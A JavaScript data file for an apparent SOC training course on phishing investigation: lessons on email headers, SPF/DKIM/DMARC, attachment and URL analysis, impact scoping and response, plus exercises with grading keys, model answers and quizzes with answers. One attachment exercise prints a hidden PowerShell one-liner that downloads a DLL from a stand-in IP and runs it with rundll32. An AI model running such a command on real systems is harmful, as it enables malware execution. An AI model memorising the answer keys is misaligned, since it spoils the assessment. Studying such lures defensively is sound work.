/* Course 5 — Phishing and email investigation: lessons and module checkpoints */
window.SOC = window.SOC || {};
(function (S) {
  S.lessons = S.lessons || {}; S.quizzes = S.quizzes || {};
  const L = S.lessons, Q = S.quizzes;

  L["c5.1"] = [
    { id: "c5-1-a", t: "Reading a header from the bottom up", mins: 90,
      obj: ["Read the Received chain backwards to find the true origin", "Tell the envelope sender (Return-Path) from the header From and the display name", "Use Message-ID, Reply-To and X- headers as evidence"],
      body: `
<figure><svg class="dia" viewBox="0 0 640 170" role="img" aria-label="Received chain read bottom up">
<rect class="d4" x="10" y="10" width="300" height="30" rx="5"/><text x="20" y="30" font-size="12">Received: by mx.cv-corp (your gateway) — added LAST</text>
<rect class="d3" x="10" y="50" width="300" height="30" rx="5"/><text x="20" y="70" font-size="12">Received: from relay.sender-isp — middle hop</text>
<rect class="d1" x="10" y="90" width="300" height="30" rx="5"/><text x="20" y="110" font-size="12">Received: from [203.0.113.7] — first hop, ORIGIN</text>
<path class="dl" d="M330 110v-80"/><text x="340" y="70" font-size="12">Read upwards: each server adds its line</text><text x="340" y="88" font-size="12">on top. Only lines added by servers you</text><text x="340" y="106" font-size="12">trust (your own) cannot be forged.</text>
<text x="10" y="150" font-size="12">Everything below your own gateway's line was written by someone else and can be faked.</text></svg></figure>
<table class="t stack"><thead><tr><th>Field</th><th>Set by</th><th>What it tells you</th></tr></thead><tbody>
<tr><td data-l="Field"><b>Display name</b> (“IT Service Desk”)</td><td data-l="Set by">Sender, freely</td><td data-l="Tells">Nothing. It is the first thing users read and the easiest thing to fake.</td></tr>
<tr><td data-l="Field"><b>From:</b> address</td><td data-l="Set by">Sender</td><td data-l="Tells">The identity the message claims; DMARC checks it against SPF/DKIM</td></tr>
<tr><td data-l="Field"><b>Return-Path</b> (envelope MAIL FROM)</td><td data-l="Set by">Sending server; written by the receiver</td><td data-l="Tells">Where bounces go; the domain SPF checks</td></tr>
<tr><td data-l="Field"><b>Reply-To</b></td><td data-l="Set by">Sender</td><td data-l="Tells">Where replies go. Different from From on a “personal” request = classic BEC</td></tr>
<tr><td data-l="Field"><b>Received</b></td><td data-l="Set by">Each server</td><td data-l="Tells">The path. The lowest line your trusted gateway accepted from is the true sending server</td></tr>
<tr><td data-l="Field"><b>Message-ID</b></td><td data-l="Set by">Originating system</td><td data-l="Tells">Domain often reveals the real sending platform; unique key for searching the gateway</td></tr>
<tr><td data-l="Field"><b>Authentication-Results</b></td><td data-l="Set by">Your gateway</td><td data-l="Tells">SPF/DKIM/DMARC verdicts as your server saw them — trust only the one your server added</td></tr>
<tr><td data-l="Field"><b>X-Mailer, X-Originating-IP</b></td><td data-l="Set by">Varies</td><td data-l="Tells">Sending software or client IP; useful but forgeable</td></tr></tbody></table>
<h4>Method</h4><ol><li>Get the original (.eml / “show original”), never a forwarded copy — forwarding replaces the headers with the reporter's.</li><li>Find your gateway's top Received line and the hop it accepted from: that IP is the real sender.</li><li>Compare display name, From, Return-Path, Reply-To and Message-ID domains. List every mismatch.</li><li>Read your gateway's Authentication-Results.</li><li>Only then read the body.</li></ol>`,
      res: ["mxtool", "phishtool", "sbt"],
      practice: `<ol><li>Open three emails in your own mailbox (Gmail: “Show original”; Outlook: File → Properties). For each, write the true sending IP, the Return-Path domain and the Message-ID domain.</li><li>Paste one into MXToolbox's header analyzer and compare its hop list with yours.</li></ol>`,
      ex: { type: "text", prompt: "A reported email shows: display name “Payroll Team”, From <code>payroll@cv-corp.example</code>, Return-Path <code>&lt;bounce-77@mail.blastsender.example&gt;</code>, Reply-To <code>payroll.cvcorp@freemail.example</code>, Message-ID <code>&lt;a91f…@mail.blastsender.example&gt;</code>; your gateway's line says it received it from 198.51.100.33. List what each mismatch tells you.",
        keys: [["display|name", "says the display name proves nothing"], ["return.?path|envelope|bounce", "explains the Return-Path differs from From"], ["reply.?to|replies", "flags the Reply-To to a free-mail address"], ["message.?id", "uses the Message-ID domain to identify the real platform"], ["198\\.51\\.100\\.33|sending (ip|server)|origin", "names the real sending IP"], ["dmarc|spf|align", "plans to check authentication alignment"]],
        model: "The display name and From claim internal payroll, but the envelope (Return-Path) and Message-ID both come from a bulk-mail platform (blastsender), so the message was not sent by your mail system; 198.51.100.33 is the true sending server. Reply-To diverts replies to a free-mail account the attacker controls — the purpose is a conversation (BEC or payroll diversion). Next: check Authentication-Results — with From your own domain, DMARC should fail unless the platform is authorised; and search the gateway for the same Message-ID domain or sending IP to find other recipients." },
      done: ["Exercise submitted", "You can read a Received chain backwards", "You extracted sender IP, Return-Path and Message-ID from three real emails"] },
  ];

  L["c5.2"] = [
    { id: "c5-2-a", t: "SPF, DKIM, DMARC — what a pass and a fail actually prove", mins: 80,
      obj: ["Explain what each mechanism checks and against which domain", "Explain alignment and why DMARC needs it", "Avoid the two classic errors: “pass means safe” and “fail means phishing”"],
      body: `
<table class="t stack"><thead><tr><th></th><th>Checks</th><th>Domain checked</th><th>Pass proves</th><th>Does not prove</th></tr></thead><tbody>
<tr><td data-l=""><b>SPF</b></td><td data-l="Checks">Is the sending IP listed in the domain's SPF DNS record?</td><td data-l="Domain">Return-Path (envelope) domain</td><td data-l="Pass">The server may send for <i>that envelope domain</i></td><td data-l="Not">Anything about the From address users see; breaks on forwarding</td></tr>
<tr><td data-l=""><b>DKIM</b></td><td data-l="Checks">Signature over headers/body with the key published at <code>selector._domainkey.domain</code></td><td data-l="Domain">The <code>d=</code> domain in the signature</td><td data-l="Pass">The message was signed by <i>that d= domain</i> and not changed since</td><td data-l="Not">That d= is the brand the user thinks they see</td></tr>
<tr><td data-l=""><b>DMARC</b></td><td data-l="Checks">Did SPF or DKIM pass <i>and align</i> with the From domain?</td><td data-l="Domain">Header From domain</td><td data-l="Pass">The visible From domain authorised this message</td><td data-l="Not">That the domain is honest — attackers own domains with perfect DMARC</td></tr></tbody></table>
<h4>Alignment</h4><p>SPF can pass for <code>mail.blastsender.example</code> while the From says <code>cv-corp.example</code>. DMARC exists to catch that: it passes only if the passing SPF or DKIM domain matches (aligns with) the From domain. Policies: <code>p=none</code> (report only), <code>quarantine</code>, <code>reject</code>.</p>
<h4>Reading results</h4><pre class="log">Authentication-Results: mx.cv-corp.example;
  spf=pass smtp.mailfrom=cv-corp-support.example;
  dkim=pass header.d=cv-corp-support.example;
  dmarc=pass header.from=cv-corp-support.example</pre>
<p>Everything passes — for a <b>lookalike domain the attacker registered two days ago</b>. Authentication answers “did this domain send it?”, not “is this domain who it pretends to be?”. Conversely <code>spf=fail</code> on a genuine newsletter forwarded by a mailing list is common and harmless.</p>
<div class="callout">Report it as: “SPF, DKIM and DMARC all pass for cv-corp-support[.]example, a domain registered on 1 Dec 2026 that imitates cv-corp.example. Authentication confirms the attacker controls that domain; it does not make the email legitimate.”</div>`,
      res: ["cfMail", "mxtool"],
      practice: `<ol><li>Look up the SPF and DMARC records of three domains you receive mail from (MXToolbox SPF and DMARC lookups).</li><li>In the headers of one newsletter, find the DKIM <code>d=</code> domain and say whether it aligns with From.</li></ol>`,
      ex: { type: "mcq", prompt: "An email from <code>ceo@cv-corp.example</code> (your own domain) shows <code>spf=pass smtp.mailfrom=sendgrid.example; dkim=pass header.d=sendgrid.example; dmarc=fail</code>. What is the best reading?",
        o: ["Legitimate — SPF and DKIM passed", "Neither SPF nor DKIM aligned with cv-corp.example, so DMARC failed: the message was not authorised by your domain; treat as spoofing unless the platform is a known, approved sender for your organisation", "DMARC failure means it is definitely malware", "Authentication results are irrelevant"],
        a: 1, model: "Option 2. Both passes are for sendgrid.example, not for your domain, so alignment fails. Some organisations legitimately send through such platforms without setting up alignment — check whether it is an approved sender before concluding — but an unaligned email claiming to be your CEO is a strong spoofing indicator. It says nothing about malware." },
      done: ["Exercise submitted", "You can state what SPF, DKIM and DMARC each check, and alignment", "You read SPF/DMARC records for three real domains"] },
  ];

  L["c5.3"] = [
    { id: "c5-3-a", t: "Classifying the phish", mins: 60,
      obj: ["Classify a phish as credential harvesting, BEC, malware delivery, callback or QR lure", "Name the evidence and the first response for each class", "Recognise spam and legitimate-but-scary email"],
      body: `
<table class="t stack"><thead><tr><th>Type</th><th>Goal</th><th>Tell-tales</th><th>What sets severity</th></tr></thead><tbody>
<tr><td data-l="Type"><b>Credential harvesting</b></td><td data-l="Goal">Steal passwords / session tokens</td><td data-l="Tells">Link to a login page clone (M365, DocuSign, SharePoint), often on a new or compromised domain, sometimes behind a redirect or CAPTCHA; adversary-in-the-middle kits steal the MFA session too</td><td data-l="Severity">Did anyone submit? (proxy POSTs, sign-in logs)</td></tr>
<tr><td data-l="Type"><b>Business email compromise</b></td><td data-l="Goal">Money or data by persuasion</td><td data-l="Tells">No link or attachment; impersonates an executive, supplier or colleague; urgency, secrecy, change of bank details, gift cards; Reply-To or lookalike domain; sometimes sent from a really compromised supplier mailbox</td><td data-l="Severity">Was money moved or a detail changed?</td></tr>
<tr><td data-l="Type"><b>Malware delivery</b></td><td data-l="Goal">Code execution</td><td data-l="Tells">Attachments (ISO, ZIP, HTML smuggling, OneNote, LNK, macro documents) or links to them</td><td data-l="Severity">Was it opened/executed? (EDR)</td></tr>
<tr><td data-l="Type"><b>Callback phishing</b></td><td data-l="Goal">Get the victim to phone, then install remote-access tools</td><td data-l="Tells">Fake invoice or subscription renewal with a phone number, no link</td><td data-l="Severity">Did anyone call / install RMM software?</td></tr>
<tr><td data-l="Type"><b>QR lure (“quishing”)</b></td><td data-l="Goal">Move the click to a phone, outside corporate controls</td><td data-l="Tells">QR code image for MFA re-registration or document access; URL scanners cannot read images</td><td data-l="Severity">Sign-ins from unusual devices afterwards</td></tr>
<tr><td data-l="Type"><b>Spam / marketing</b></td><td data-l="Goal">Sell</td><td data-l="Tells">Bulk sender, unsubscribe link, no impersonation</td><td data-l="Severity">None — block at user request</td></tr></tbody></table>
<div class="callout warn">Urgency, a scary subject and an external sender also describe much legitimate mail (real HR deadlines, real password-expiry notices from your own IT). Classify by evidence — sender identity, link destination, history — not by tone.</div>`,
      res: ["letsdefend", "sbt"],
      practice: `<ol><li>Take five samples from your phishing set (or LetsDefend's phishing alerts) and classify each with the table. Write one line of evidence per classification.</li></ol>`,
      ex: { type: "text", prompt: "Classify each and give the one piece of evidence you would cite: (A) PDF invoice for a “Norton renewal $399” with a phone number and no links; (B) email from your real supplier's genuine domain (DKIM aligned) asking you to use new bank details — the supplier's mailbox was recently reported compromised; (C) “Scan to re-register your MFA” with only a QR image.",
        keys: [["callback|phone|call", "classifies A as callback phishing"], ["bec|business email|invoice fraud|payment|vendor|supplier compromise", "classifies B as BEC / vendor email compromise"], ["genuine|real|compromised (mailbox|account)|legitimate domain", "notes B comes from the real, compromised mailbox (authentication passes)"], ["qr|quish", "classifies C as a QR lure"], ["phone|mobile|outside|scanner", "explains why the QR moves the victim outside controls"]],
        model: "(A) Callback phishing — the evidence is a phone number as the only call to action on a fake subscription invoice; the harm comes later through the call (remote-access tool install). (B) Business email compromise via a compromised supplier mailbox — authentication passes because it really is their mailbox; the evidence is the change-of-bank-details request, which must be verified by calling the supplier on a number already on file. (C) QR-code credential phishing — the evidence is the QR image as the only link, which moves the victim to a personal phone where URL scanning and proxy controls do not apply; decode the QR safely and analyse the URL." },
      done: ["Exercise submitted", "You can name five phishing classes and the severity question for each"] },
  ];

  L["c5.4"] = [
    { id: "c5-4-a", t: "Attachment analysis without getting burned", mins: 90,
      obj: ["Handle attachments safely and hash them first", "Inspect Office macros and scripts statically", "Submit to a sandbox and read the report critically"],
      body: `
<h4>Rules</h4><ul><li>Only in the isolated analysis VM, snapshot first, host-only or no network.</li><li>Hash before anything (<code>sha256sum</code>, <code>Get-FileHash</code>) and search the hash. A known hash may end the analysis.</li><li>Public sandboxes (ANY.RUN and Joe Sandbox community tiers) <b>publish</b> what you upload. Never upload an attachment that may contain company or customer data — submit the hash or the URL instead, or use a private sandbox your SOC licenses.</li></ul>
<h4>File type versus extension</h4><p><code>file attachment.pdf</code> or the first bytes: <code>%PDF</code>, <code>PK</code> (ZIP / OOXML), <code>D0 CF 11 E0</code> (old OLE Office), <code>MZ</code> (executable). Archives and disk images (ZIP, 7z, ISO, IMG) are used to carry LNK, JS, HTA or EXE files past filters and to drop the Mark-of-the-Web.</p>
<h4>Office documents</h4><ul><li><code>olevba document.docm</code> (oletools) extracts VBA and flags auto-execution (<code>AutoOpen</code>, <code>Document_Open</code>) and suspicious calls (<code>Shell</code>, <code>CreateObject("WScript.Shell")</code>, <code>URLDownloadToFile</code>).</li><li><code>oleid</code> gives a summary; <code>rtfobj</code> for RTF; check for external template injection (a remote <code>.dotm</code> in <code>word/_rels/settings.xml.rels</code>).</li><li>Macros from the internet are blocked by default in current Microsoft 365, which is why attackers moved to LNK, ISO, OneNote and HTML smuggling.</li></ul>
<h4>Scripts and HTML</h4><p>Read them as text. Deobfuscate step by step in CyberChef (From Base64, Decode text UTF-16LE, URL decode). HTML attachments that build a file in JavaScript (<code>atob</code>, <code>Blob</code>, <code>msSaveOrOpenBlob</code>) are HTML smuggling; HTML that renders a login form posting elsewhere is credential phishing that never touched a URL scanner.</p>
<h4>Reading a sandbox report</h4><ul><li>Look at <b>behaviour</b>: process tree, files dropped, network connections, registry autoruns. Extract IOCs from those.</li><li>A “no threats detected” verdict can mean the sample detected the sandbox, needed user interaction, needed a password, or waited longer than the run. Absence of behaviour is not proof of innocence.</li><li>A malicious verdict built only on generic signatures (“packed”, “uses PowerShell”) needs your judgement.</li></ul>`,
      res: ["anyrun", "joe", "vt", "cyberchef"],
      practice: `<ol><li>In the analysis VM, install oletools (<code>pip install oletools</code>) and run <code>olevba</code> on a macro sample from your phishing set (or a benign macro document you write yourself).</li><li>Search one attachment hash on VirusTotal and read the Behavior tab, not just the score.</li><li>Open a public ANY.RUN or Joe Sandbox report for a known family and list its network IOCs.</li></ol>`,
      ex: { type: "text", prompt: "An attachment <code>Remittance_0412.pdf.iso</code> contains <code>Remittance_0412.lnk</code> whose target is <code>C:\\Windows\\System32\\cmd.exe /c start /min powershell -w hidden -c iwr hxxp://198.51.100.70/r.dll -OutFile $env:TEMP\\r.dll; rundll32 $env:TEMP\\r.dll,Start</code>. Describe the chain, the IOCs, and what you would check on the recipient's endpoint.",
        keys: [["iso|disk image|container|motw|mark.of.the.web", "explains the ISO container (bypassing filters / Mark-of-the-Web)"], ["lnk|shortcut", "identifies the LNK as the trigger"], ["powershell|iwr|download", "identifies the PowerShell download"], ["rundll32|dll", "identifies rundll32 execution of the DLL"], ["198\\.51\\.100\\.70", "extracts the IP"], ["r\\.dll|temp", "extracts the dropped file path"], ["edr|4688|process|sysmon|mounted|opened", "checks the endpoint for execution"]],
        model: "Chain: double-extension ISO (mounts as a drive, which helps the contents escape Mark-of-the-Web and mail filters) → user clicks the LNK disguised as a document → hidden cmd → hidden PowerShell downloads r.dll from 198.51.100.70 into %TEMP% → rundll32 runs its <code>Start</code> export. IOCs: hxxp://198.51.100.70/r.dll, %TEMP%\\r.dll (hash once retrieved), the ISO and LNK hashes, filename Remittance_0412. Endpoint checks: was the ISO mounted / LNK opened (EDR file and process events, 4688/Sysmon 1 for cmd → powershell → rundll32), any connection to 198.51.100.70, r.dll present, follow-on network activity from rundll32. Execution confirmed = endpoint incident; escalate." },
      done: ["Exercise submitted", "You ran olevba on a document", "You read a sandbox report's behaviour sections and extracted IOCs"] },
  ];

  L["c5.5"] = [
    { id: "c5-5-a", t: "URLs, redirects and infrastructure", mins: 70,
      obj: ["Defang and refang URLs correctly", "Follow redirect chains without visiting them from your workstation", "Use domain age, certificate and hosting to judge a URL"],
      body: `
<h4>Defang everything you write down</h4><p><code>hxxps://login-cv-corp[.]example/owa</code>, <code>203.0.113[.]7</code>, <code>user[@]example.com</code>. CyberChef has “Defang URL”.</p>
<h4>Anatomy of a phishing URL</h4><pre class="log">https://cv-corp.example.login-secure.example/owa/?u=a.lee@cv-corp.example
        └── subdomain (decoration) ──┘ └─ registered domain ─┘       └ victim's address pre-filled</pre>
<p>Read the registered domain right-to-left from the first single slash. Pre-filled email addresses and unique tokens show the link was made for that recipient; never open such a link in a way that confirms the recipient to the attacker.</p>
<h4>Redirects</h4><p>Phishing hides behind legitimate redirectors (marketing click-trackers, open redirects on big sites, URL shorteners, Google AMP), CAPTCHAs and geofencing. Use <b>urlscan.io</b> (set visibility to <i>private</i> or <i>unlisted</i> where the URL contains a user's address — public scans are visible to everyone) to see the final page, the redirect chain, the screenshot and where forms post.</p>
<h4>Infrastructure questions</h4><table class="t stack"><tbody>
<tr><td><b>Domain age</b></td><td>whois creation date; days old is a strong signal, years old is not proof of safety (compromised sites)</td></tr>
<tr><td><b>Certificate</b></td><td>issue date (crt.sh / urlscan), names on it</td></tr>
<tr><td><b>Hosting</b></td><td>bulk hosting, free web builders, IPFS gateways, cloud storage links — legitimate services abused</td></tr>
<tr><td><b>Reputation</b></td><td>URLhaus, VirusTotal URL scan — read sceptically (C8)</td></tr>
<tr><td><b>Page content</b></td><td>brand logo, where the form posts (<code>action=</code>), JavaScript sending credentials to a Telegram bot or a different domain</td></tr></tbody></table>`,
      res: ["urlscan", "urlhaus", "vt", "cyberchef"],
      practice: `<ol><li>Take three URLs from your phishing set. Defang them in your notes.</li><li>Submit each to urlscan.io as <i>unlisted</i>. Record the final URL, redirect count, page title, domain age and where the form posts.</li></ol>`,
      ex: { type: "text", prompt: "Defang and analyse this URL: <code>https://sharepoint.com.docs-view.example/s/Finance?e=a.lee@cv-corp.example</code>. urlscan shows a Microsoft-styled login page whose form posts to <code>https://api.telegram.org/bot…/sendMessage</code>; whois says docs-view.example was created yesterday.",
        keys: [["hxxps|\\[\\.\\]", "defangs the URL"], ["docs-view\\.example|registered domain|real domain", "identifies docs-view.example as the registered domain"], ["subdomain|decorat|sharepoint\\.com is not", "explains sharepoint.com is only a subdomain decoration"], ["telegram|bot|exfil", "explains credentials go to a Telegram bot"], ["yesterday|new|age|created", "uses the domain age"], ["e=|pre.?fill|email|targeted", "notes the pre-filled recipient address"]],
        model: "Defanged: <code>hxxps://sharepoint.com.docs-view[.]example/s/Finance?e=a.lee[@]cv-corp[.]example</code>. The registered domain is docs-view.example; “sharepoint.com” is only a subdomain label to fool the reader. The domain is one day old, the page imitates a Microsoft login, and the form sends what is typed straight to a Telegram bot — credential harvesting with no attacker web server needed. The e= parameter pre-fills a.lee's address: targeted, and visiting it un-sandboxed could confirm the address. Verdict: malicious credential phish; next, check proxy logs for anyone who reached docs-view.example and sign-in logs for those users." },
      done: ["Exercise submitted", "You can find the registered domain in any URL", "You analysed three URLs with urlscan using unlisted visibility"] },
  ];

  L["c5.6"] = [
    { id: "c5-6-a", t: "Impact: received, opened, clicked, submitted", mins: 60,
      obj: ["Answer the four impact questions with the right data source", "Set severity from impact, not from how scary the email looks", "Scope a campaign by sender, subject, URL and attachment hash"],
      body: `
<figure><svg class="dia" viewBox="0 0 640 120" role="img" aria-label="Impact funnel">
<rect class="d1" x="10" y="20" width="140" height="70" rx="6"/><text x="22" y="48" font-size="13">Received</text><text x="22" y="68" font-size="11">gateway message trace</text>
<rect class="d2" x="165" y="28" width="140" height="54" rx="6"/><text x="177" y="52" font-size="13">Opened / clicked</text><text x="177" y="70" font-size="11">proxy, safe-links logs</text>
<rect class="d3" x="320" y="34" width="140" height="42" rx="6"/><text x="332" y="54" font-size="13">Submitted / ran</text><text x="332" y="70" font-size="11">POST, EDR</text>
<rect class="d4" x="475" y="40" width="150" height="30" rx="6"/><text x="485" y="60" font-size="13">Account used?</text>
<path class="dl" d="M150 55h15M305 55h15M460 55h15"/></svg><figcaption>Severity rises at each step. The last box — sign-ins from the attacker — is what turns a phishing alert into an account-compromise incident.</figcaption></figure>
<table class="t stack"><thead><tr><th>Question</th><th>Data source</th></tr></thead><tbody>
<tr><td data-l="Question">Who else received it?</td><td data-l="Source">Mail gateway / Exchange message trace by sender, subject, Message-ID, URL or attachment hash</td></tr>
<tr><td data-l="Question">Who clicked?</td><td data-l="Source">Proxy / DNS logs for the domain; Safe Links / URL-rewrite click logs</td></tr>
<tr><td data-l="Question">Who submitted credentials?</td><td data-l="Source">Proxy: a POST to the phishing page; user interview</td></tr>
<tr><td data-l="Question">Was the account used?</td><td data-l="Source">Identity sign-in logs (new IP, country, device, MFA prompts), mailbox rules created, OAuth consents</td></tr>
<tr><td data-l="Question">Did an attachment run?</td><td data-l="Source">EDR process tree on recipients' endpoints</td></tr></tbody></table>
<h4>Severity guide</h4><ul><li>Delivered, nobody clicked, blocked domain: <b>low</b>.</li><li>Clicked, no submission or execution: <b>medium</b>.</li><li>Credentials submitted or payload executed: <b>high</b>.</li><li>Attacker sign-in confirmed, mailbox rules, money moved, or executive/admin account: <b>high–critical</b>.</li></ul>`,
      res: ["letsdefend"],
      practice: `<ol><li>For two samples you analysed, write the exact search you would run in a message trace and in the proxy logs to answer “who received” and “who clicked”.</li></ol>`,
      ex: { type: "mcq", prompt: "A credential phish reached 46 users. Proxy logs show 5 GETs to the page and one POST from l.ward. Sign-in logs show l.ward signed in successfully from a new country 9 minutes later. What is the severity and the most urgent action?",
        o: ["Low — only one user", "Medium — purge the email", "High: confirmed account compromise — revoke l.ward's sessions and reset the password (per playbook / via Tier 2), check for new mailbox rules and MFA methods, purge the email from all 46 mailboxes, block the domain, check the 5 clickers", "Critical — shut down email for the company"],
        a: 2, model: "Option 3. The attacker sign-in turns a phish into an account compromise, so containment of l.ward (session revocation and reset, check persistence such as inbox rules and newly registered MFA methods) comes first, then campaign clean-up. One victim is enough for high; shutting down email is disproportionate." },
      done: ["Exercise submitted", "You can name the data source for each impact question"] },
  ];

  L["c5.7"] = [
    { id: "c5-7-a", t: "Response actions and who does them", mins: 50,
      obj: ["List the standard phishing response actions", "Separate what L1 does from what needs approval or Tier 2", "Avoid harmful over-blocking"],
      body: `
<table class="t stack"><thead><tr><th>Action</th><th>Typical owner</th><th>Watch out</th></tr></thead><tbody>
<tr><td data-l="Action">Reply to the reporter</td><td data-l="Owner">L1</td><td data-l="Watch">Thank them every time — reporting is the control you want more of</td></tr>
<tr><td data-l="Action">Search and purge from all mailboxes</td><td data-l="Owner">L1 (with tooling) or email team</td><td data-l="Watch">Search by Message-ID / sender + subject; check the count before deleting</td></tr>
<tr><td data-l="Action">Block sender / domain / URL</td><td data-l="Owner">L1 per playbook</td><td data-l="Watch">Never block a shared or legitimate domain (gmail.com, sharepoint.com, a real supplier) — block the specific address or URL</td></tr>
<tr><td data-l="Action">Password reset and session revocation</td><td data-l="Owner">L1 via playbook or Tier 2 / IAM</td><td data-l="Watch">A reset alone may leave session tokens valid — revoke sessions too</td></tr>
<tr><td data-l="Action">Check / remove inbox rules, MFA methods, OAuth apps</td><td data-l="Owner">Tier 2 / IAM</td><td data-l="Watch">Attackers hide replies with rules</td></tr>
<tr><td data-l="Action">Isolate an endpoint</td><td data-l="Owner">L1 if playbook allows, else Tier 2</td><td data-l="Watch">Only when execution is evidenced</td></tr>
<tr><td data-l="Action">Finance notification (BEC)</td><td data-l="Owner">Tier 2 / management</td><td data-l="Watch">Speed matters if a payment is in flight — the bank may recall it</td></tr></tbody></table>
<div class="callout">Benign result? Close it, tell the reporter it was legitimate and thank them. Do not block a legitimate sender because a user was nervous.</div>`,
      res: ["letsdefend"],
      practice: `<ol><li>Write your own one-page phishing response playbook: for each verdict class, the actions in order and who owns each.</li></ol>`,
      ex: { type: "text", prompt: "A colleague proposes, for a credential phish sent from a compromised Gmail account and linking to a page hosted on a sharepoint.com tenant: “block gmail.com and sharepoint.com organisation-wide, reset every recipient's password”. Explain what is wrong and what you would do instead.",
        keys: [["shared|legitimate|business|everyone|break", "explains blocking gmail.com / sharepoint.com would break legitimate business"], ["specific|exact|address|url", "blocks the specific sender address and URL instead"], ["purge|remove|delete", "purges the email"], ["clicked|submitted|post|proxy", "resets only users who clicked/submitted (evidence-based)"], ["report|abuse|microsoft|takedown", "reports the abuse to the provider"]],
        model: "Blocking gmail.com and sharepoint.com would stop legitimate mail and collaboration for the whole company — over-blocking that causes more harm than the phish. Instead: block the specific sender address and the exact malicious URL, purge the message from all mailboxes, find who clicked and who submitted from proxy and click logs, and reset passwords and revoke sessions only for those users (plus check their sign-ins and inbox rules). Report the abusive SharePoint page and Gmail account to the providers for takedown. Thank the reporter." },
      done: ["Exercise submitted", "You wrote your own phishing response playbook"] },
  ];

  L["c5.8"] = [
    { id: "c5-8-a", t: "Writing the verdict: a reusable report template", mins: 60,
      obj: ["Use one template for every sample", "State the decisive evidence in one sentence", "Sanitise samples for a public portfolio"],
      body: `
<pre class="log">Phishing analysis — Sample 07                 Analyst: … Date (UTC): …
Verdict: Malicious — credential harvesting   Severity: medium   Confidence: high
Decisive evidence: link leads to an M365 login clone on docs-view[.]example (created 1 day before delivery) posting to a Telegram bot.
Headers: From "IT Desk" &lt;it@cv-c0rp[.]example&gt; · Return-Path same · sending IP 198.51.100.33 · SPF/DKIM/DMARC pass for the lookalike
Body/lure: password expiry, 24 h deadline
URLs/attachments: hxxps://… (urlscan: unlisted, final page, form action) · no attachment
Impact: delivered 46, clicked 5, submitted 0 (proxy), no anomalous sign-ins
Actions: purged 46, blocked domain + URL, reporter thanked; no resets required
IOCs: domain, IP, URL (defanged)
ATT&amp;CK: T1566.002 Spearphishing Link</pre>
<h4>The decisive-evidence sentence</h4><p>The C5 assessment asks for “the single piece of evidence that decided it”. It must be specific and checkable: not “it looked suspicious”, but “the From domain cv-c0rp.example uses a zero for the o and was registered on 1 Dec”. For a benign email, the decisive evidence is equally specific: “aligned DKIM from the vendor's long-established domain, the same template as 40 earlier messages, and the link goes to the vendor's real site”.</p>
<h4>Sanitising for the portfolio (Project 2)</h4><p>Replace recipient names and addresses, internal hostnames and any personal data; keep the attacker infrastructure (defanged); never publish an attachment. Note the sanitisation in the README.</p>`,
      res: ["phishtool", "letsdefend"],
      practice: `<ol><li>Write samples 1–5 of your set in this template, then revise your triage checklist (keep version 1). Repeat after sample 15.</li></ol>`,
      ex: { type: "text", prompt: "Write only the Verdict, Severity, Decisive evidence and Actions lines for: an email from your real HR benefits vendor (aligned DKIM, domain 11 years old, same template as previous enrolment emails, link to the vendor's known portal) reported by a user because it says “action required by Friday”.",
        keys: [["benign|legitimate|not malicious|false positive|clean", "gives a benign verdict"], ["none|informational|low", "gives no / informational severity"], ["dkim|align", "cites aligned DKIM"], ["11 years|established|previous|same template|history", "cites history / domain age"], ["thank|reply|tell the (user|reporter)", "thanks and informs the reporter"], ["no block|not block|close", "closes without blocking"]],
        model: "Verdict: Legitimate (benign) — reported in good faith. Severity: none / informational. Decisive evidence: DKIM aligned for the vendor's 11-year-old domain, identical template to the previous enrolment emails, and the link resolves to the vendor's known benefits portal. Actions: closed with no blocking or purge; replied to the reporter to confirm it is genuine and thank them for reporting." },
      done: ["Exercise submitted", "You wrote five samples in the template (Project 2 underway)", "Checklist v1 saved; v2 after sample 15"] },
  ];

  Q["c5.1"] = [
    { q: "Which Received line identifies the true sending server?", o: ["The top line", "The hop just below your own gateway's line — the server your gateway accepted the message from", "The bottom line, always", "Any line with an IP"], a: 1, why: "Lines below your gateway were written by others and can be forged." },
    { q: "Why should you analyse the original .eml rather than the user's forward?", o: ["It is smaller", "Forwarding replaces the headers with the reporter's own", "Forwards are encrypted", "No reason"], a: 1, why: "A forward is a new email from the reporter." },
    { q: "From is <code>ceo@cv-corp.example</code> but Reply-To is a free-mail address. This suggests:", o: ["A mailing list", "Replies are being diverted to the attacker — typical BEC", "A DKIM failure", "Normal executive behaviour"], a: 1, why: "The attacker wants the conversation, not the bounce." },
    { q: "How much should you trust the display name?", o: ["Fully", "Not at all — it is set freely by the sender", "Only for internal mail", "Only if DMARC passes"], a: 1, why: "It is decoration." },
  ];
  Q["c5.2"] = [
    { q: "SPF checks the sending IP against which domain?", o: ["Header From", "The envelope sender (Return-Path / MAIL FROM) domain", "Reply-To", "DKIM d="], a: 1, why: "That is why DMARC alignment exists." },
    { q: "SPF, DKIM and DMARC all pass. Conclusion?", o: ["The email is safe", "The sending domain authorised it — which says nothing about whether the domain is honest", "It is internal", "It has no attachments"], a: 1, why: "Attackers authenticate their own lookalike domains." },
    { q: "What does DMARC add to SPF and DKIM?", o: ["Encryption", "Alignment with the visible From domain, plus a policy", "Spam scoring", "Attachment scanning"], a: 1, why: "DMARC ties the passing mechanism to what the user sees." },
    { q: "A genuine newsletter, forwarded by a mailing list, shows spf=fail. Most likely?", o: ["Phishing", "Forwarding broke SPF — common and harmless on its own", "Malware", "DKIM tampering"], a: 1, why: "SPF does not survive forwarding through a different server." },
  ];
  Q["c5.3"] = [
    { q: "An email with no link or attachment asks accounts payable to update a supplier's bank details urgently. Class?", o: ["Credential harvesting", "Business email compromise", "Malware delivery", "Spam"], a: 1, why: "Persuasion for money, no payload." },
    { q: "Why do attackers use QR codes?", o: ["They are cheaper", "They move the click to a phone outside corporate URL scanning and proxies", "Email cannot block them by law", "QR codes encrypt URLs"], a: 1, why: "Image-only links evade URL rewriting and the victim's phone is usually unmanaged." },
    { q: "Fake invoice with a phone number and no links. Class?", o: ["Spam", "Callback phishing", "BEC", "Legitimate"], a: 1, why: "The phone call is the payload delivery channel." },
    { q: "What decides a classification?", o: ["Tone and urgency", "Evidence: sender identity, link destination, payload, history", "The user's feeling", "The subject line"], a: 1, why: "Legitimate mail can be urgent and scary too." },
  ];
  Q["c5.4"] = [
    { q: "What is the first thing you do with a suspicious attachment?", o: ["Open it in the VM", "Hash it and look the hash up", "Upload it to a public sandbox", "Forward it to colleagues"], a: 1, why: "A known hash may end the analysis safely." },
    { q: "Why must you be careful with public sandbox submissions?", o: ["They are slow", "Uploaded files become visible to others — may leak company or customer data", "They infect your PC", "They are illegal"], a: 1, why: "Submit hashes or URLs, or use a private sandbox, for sensitive files." },
